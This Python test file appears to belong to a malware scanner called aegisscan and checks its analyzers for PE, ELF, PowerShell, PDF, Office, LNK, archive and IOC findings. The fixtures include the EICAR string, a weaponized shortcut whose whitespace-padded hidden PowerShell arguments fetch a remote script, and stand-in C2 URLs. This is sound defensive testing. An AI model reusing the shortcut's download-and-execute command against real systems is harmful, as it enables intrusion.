"""Tests for YARA-X, PE, Authenticode, ELF, Script, PDF, OOXML, LNK, Archive, and IOC analyzers."""

import sys
from pathlib import Path

from aegisscan.analyzers.archive_analyzer import analyze_archive
from aegisscan.analyzers.authenticode import _trim_asn1_der_padding, verify_authenticode
from aegisscan.analyzers.document_analyzer import analyze_lnk, analyze_office_document, analyze_pdf
from aegisscan.analyzers.elf_macho_analyzer import analyze_elf_or_macho
from aegisscan.analyzers.pe_analyzer import analyze_pe
from aegisscan.analyzers.script_analyzer import analyze_script
from aegisscan.analyzers.strings_ioc import extract_iocs_from_bytes
from aegisscan.analyzers.yara_engine import compile_ruleset, scan_bytes_yara
from tests.fixtures_generator import (
    make_synthetic_elf64_rwx,
    make_synthetic_lnk,
    make_synthetic_malicious_pdf,
    make_synthetic_minimal_pe,
    make_synthetic_obfuscated_ps1,
    make_synthetic_ooxml_external_template,
    make_synthetic_zip_bomb,
    make_synthetic_zipslip,
)


def test_yara_ruleset_compilation_and_in_memory_eicar() -> None:
    bundle = compile_ruleset()
    assert bundle.rules is not None
    assert not bundle.compile_errors
    assert bundle.total_rules >= 15

    # Construct EICAR purely in RAM via split tokens (never touches disk)
    eicar_mem = (
        b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$"
        b"EICAR-STANDARD-ANTIVIRUS-"
        b"TEST-FILE!$H+H*"
    )
    hits = scan_bytes_yara(bundle.rules, eicar_mem)
    assert any(h.rule_id == "YARA_Aegis_EICAR_Test_File" for h in hits)


def test_pe_analyzer_rwx_entropy_packer_timestamp(tmp_path: Path) -> None:
    pe_bytes = make_synthetic_minimal_pe(rwx=True, high_entropy_section=True, section_name=b"UPX0\x00\x00\x00\x00")
    pe_path = tmp_path / "sample.exe"
    pe_path.write_bytes(pe_bytes)

    findings, meta, _ = analyze_pe(pe_path, raw_bytes=pe_bytes)
    rule_ids = {f.rule_id for f in findings}
    assert "PE_RWX_SECTION" in rule_ids
    assert "PE_HIGH_ENTROPY_SECTION" in rule_ids
    assert "PE_KNOWN_PACKER_SECTION" in rule_ids
    assert "PE_ANOMALOUS_TIMESTAMP" in rule_ids
    assert meta["architecture"] == "x86"


def test_authenticode_on_real_windows_signed_binary() -> None:
    if sys.platform != "win32":
        return
    # Verify both a catalog-signed OS binary AND an embedded-signed Windows binary
    notepad = Path(r"C:\Windows\System32\notepad.exe")
    if notepad.is_file():
        sig, findings = verify_authenticode(notepad)
        assert sig.checked is True
        assert sig.is_valid is True
        assert sig.status in ("valid", "valid_catalog")
        assert findings == []

    mpcmd = Path(r"C:\Program Files\Windows Defender\MpCmdRun.exe")
    if mpcmd.is_file():
        sig2, findings2 = verify_authenticode(mpcmd)
        assert sig2.checked is True
        assert sig2.is_valid is True
        assert findings2 == []


def test_elf_rwx_and_suspicious_symbols() -> None:
    elf_bytes = make_synthetic_elf64_rwx()
    findings, meta = analyze_elf_or_macho(elf_bytes, "application/x-elf")
    ids = {f.rule_id for f in findings}
    assert meta["elf_bits"] == 64
    assert "ELF_RWX_SEGMENT" in ids
    assert "ELF_UPX_PACKED" in ids
    assert "ELF_SYM_MEMFD_CREATE" in ids


def test_script_analyzer_ps_encoded_and_defender_tamper() -> None:
    ps_bytes = make_synthetic_obfuscated_ps1()
    findings, meta = analyze_script(ps_bytes, ".ps1")
    ids = {f.rule_id for f in findings}
    assert "SCRIPT_PS_ENCODED_COMMAND" in ids
    assert "SCRIPT_PS_DOWNLOAD_EXEC" in ids
    assert "SCRIPT_DEFENDER_DISABLE" in ids
    assert "SCRIPT_HIDDEN_PS_EXEC" in ids
    assert meta.get("decoded_ps_commands")

    # Verify IOC extraction & mandatory defanging
    iocs = extract_iocs_from_bytes(ps_bytes + b"\nhttps://c2.bad-domain.example/beacon\n")
    assert any("hxxps://c2[.]bad-domain[.]example/beacon" in i.value_defanged for i in iocs)


def test_document_pdf_ooxml_and_lnk(tmp_path: Path) -> None:
    # PDF
    pdf_path = tmp_path / "test.pdf"
    pdf_path.write_bytes(make_synthetic_malicious_pdf())
    pdf_findings, _ = analyze_pdf(pdf_path)
    pdf_ids = {f.rule_id for f in pdf_findings}
    assert "PDF_OBFUSCATED_KEYWORDS" in pdf_ids
    assert "PDF_AUTORUN_JS_COMBO" in pdf_ids
    assert "PDF_LAUNCH_ACTION" in pdf_ids

    # OOXML External Template Injection
    docx_path = make_synthetic_ooxml_external_template(tmp_path / "phish.docx")
    doc_findings, _ = analyze_office_document(docx_path, "application/ooxml")
    assert any(f.rule_id == "OFFICE_EXTERNAL_TEMPLATE_INJECTION" for f in doc_findings)

    # Weaponized .lnk
    lnk_path = tmp_path / "Invoice.pdf.lnk"
    lnk_bytes = make_synthetic_lnk(
        r"..\..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        (" " * 60) + "-w hidden -ep bypass -enc SQBFAFgA https://198.51.100.8/p.ps1",
    )
    lnk_path.write_bytes(lnk_bytes)
    lnk_findings, lnk_meta = analyze_lnk(lnk_path)
    lnk_ids = {f.rule_id for f in lnk_findings}
    assert "LNK_WEAPONIZED_LOLBIN_SHORTCUT" in lnk_ids
    assert "LNK_ARGUMENT_WHITESPACE_PADDING" in lnk_ids
    assert lnk_meta["lnk_show_minimized"] is True


def test_archive_zip_bomb_and_zipslip_defense(tmp_path: Path) -> None:
    bundle = compile_ruleset()

    bomb = make_synthetic_zip_bomb(tmp_path / "bomb.zip", uncompressed_mb=8)
    bomb_findings, _ = analyze_archive(bomb, "application/zip", yara_rules=bundle.rules)
    assert any(f.rule_id == "ARCHIVE_ZIP_BOMB" for f in bomb_findings)

    slip = make_synthetic_zipslip(tmp_path / "slip.zip")
    slip_findings, _ = analyze_archive(slip, "application/zip", yara_rules=bundle.rules)
    assert any(f.rule_id == "ARCHIVE_PATH_TRAVERSAL" for f in slip_findings)


def test_asn1_padding_trim_and_ioc_noise_filtering() -> None:
    # ASN.1 SEQUENCE (0x30) of length 4 + 4 bytes of trailing Windows alignment zero-padding
    padded = b"\x30\x04\x01\x02\x03\x04\x00\x00\x00\x00"
    assert _trim_asn1_der_padding(padded) == b"\x30\x04\x01\x02\x03\x04"

    # Version numbers (3.1.5.0, 5.1.0.0) & ASN.1 cert URLs must be filtered; real IOCs kept & defanged
    sample = (
        b"FSR version 3.1.5.0 and OS 5.1.0.0 and 6.0.0.0\n"
        b"http://www.microsoft.com0\n"
        b"http://www.microsoft.com/windows0\n"
        b"beacon 93.184.216.34 https://evil-c2.example/drop.bin\n"
    )
    iocs = extract_iocs_from_bytes(sample)
    vals = {i.value_defanged for i in iocs}
    assert "3[.]1[.]5[.]0" not in vals
    assert "5[.]1[.]0[.]0" not in vals
    assert "6[.]0[.]0[.]0" not in vals
    assert not any("microsoft" in v for v in vals)
    assert "93[.]184[.]216[.]34" in vals
    assert "hxxps://evil-c2[.]example/drop.bin" in vals

